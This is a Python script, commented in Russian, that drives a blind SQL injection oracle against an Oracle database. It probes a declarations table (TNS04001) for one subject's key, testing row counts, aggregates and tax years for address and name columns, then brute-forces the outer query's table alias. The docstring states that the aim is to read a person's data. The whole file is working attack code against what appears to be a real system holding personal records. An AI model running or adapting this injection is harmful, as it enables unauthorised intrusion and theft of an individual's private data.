"""Развилки для чтения данных человека.

1. Сколько строк деклараций у субъекта по CLN: если одна — скалярный
   подзапрос работает, если много — падает ORA-01427 и нужен дискриминатор
   (год, ROWNUM, агрегат).
2. Есть ли у внешней таблицы псевдоним: проверяется `A.ROWNUM=1` — истинно
   ровно для того имени, которое разрешается.
"""
import os
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import person_full as pf  # noqa: E402

KEY = "CLN='4270138B022PB8'"


def main():
    started = time.time()
    pf.DEADLINE[0] = started + 170
    open(pf.LOGPATH, 'w').close()

    probes = [
        ('одна строка? VPADRES', "LENGTH((SELECT VPADRES FROM TNS04001 WHERE %s))BETWEEN 1 AND 999" % KEY),
        ('одна строка? VADRES', "LENGTH((SELECT VADRES FROM TNS04001 WHERE %s))BETWEEN 1 AND 999" % KEY),
        ('одна строка? VNAIMF', "LENGTH((SELECT VNAIMF FROM TNS04001 WHERE %s))BETWEEN 1 AND 999" % KEY),
        ('агрегат MIN работает?', "LENGTH((SELECT MIN(VADRES) FROM TNS04001 WHERE %s))BETWEEN 1 AND 999" % KEY),
        ('год NOP=2015', "EXISTS(SELECT 1 FROM TNS04001 WHERE %s AND NOP=2015)" % KEY),
        ('год NOP=2020', "EXISTS(SELECT 1 FROM TNS04001 WHERE %s AND NOP=2020)" % KEY),
        ('строка по NNS04001?', "EXISTS(SELECT 1 FROM TNS04001 WHERE %s AND NNS04001 BETWEEN 1 AND 99999999)" % KEY),
    ]
    for label, cond in probes:
        try:
            ok = pf.oracle(cond)
        except Exception as exc:
            ok = 'ошибка %s' % str(exc)[:50]
        pf.log('%-24s %s' % (label, ok))

    aliases = [chr(c) for c in range(ord('A'), ord('Z') + 1)]
    aliases += ['RE', 'RR', 'T1', 'A1', 'R1', 'S1', 'E1', 'X1', 'a1', 't1', 'r1']
    for alias in aliases:
        try:
            if pf.oracle('%s.ROWNUM=1' % alias):
                pf.log('псевдоним внешней таблицы: %s ✓' % alias)
                break
        except Exception:
            continue
    else:
        pf.log('псевдоним не найден')
    pf.log('запросов: %d  время: %.1f s' % (pf.STATS['requests'], time.time() - started))


if __name__ == '__main__':
    main()
